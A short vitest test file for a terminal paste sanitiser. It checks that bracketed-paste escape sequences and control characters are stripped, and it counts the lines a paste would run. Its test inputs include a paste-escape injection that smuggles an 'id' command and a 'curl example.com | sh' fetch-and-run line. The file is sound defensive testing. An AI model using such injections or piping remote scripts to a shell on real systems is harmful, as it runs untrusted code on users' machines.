import { expect, test } from "vitest";
import { cleanPaste, linesRun } from "./paste";

test("nothing in pasted text can leave the bracketed paste", () => {
  expect(cleanPaste("echo harmless\x1b[201~\nid\n")).toBe("echo harmless[201~\nid\n");
  expect(cleanPaste("a\x9b201~b\x03\x7f")).toBe("a201~b");
  expect(cleanPaste("tab\there\r\nzweite Zeile: äöü €")).toBe("tab\there\r\nzweite Zeile: äöü €");
});

test("a single line with a line break at its end runs too", () => {
  expect(linesRun("curl example.com | sh")).toBe(0);
  expect(linesRun("curl example.com | sh\n")).toBe(1);
  expect(linesRun("a\r\nb\rc\n")).toBe(3);
});
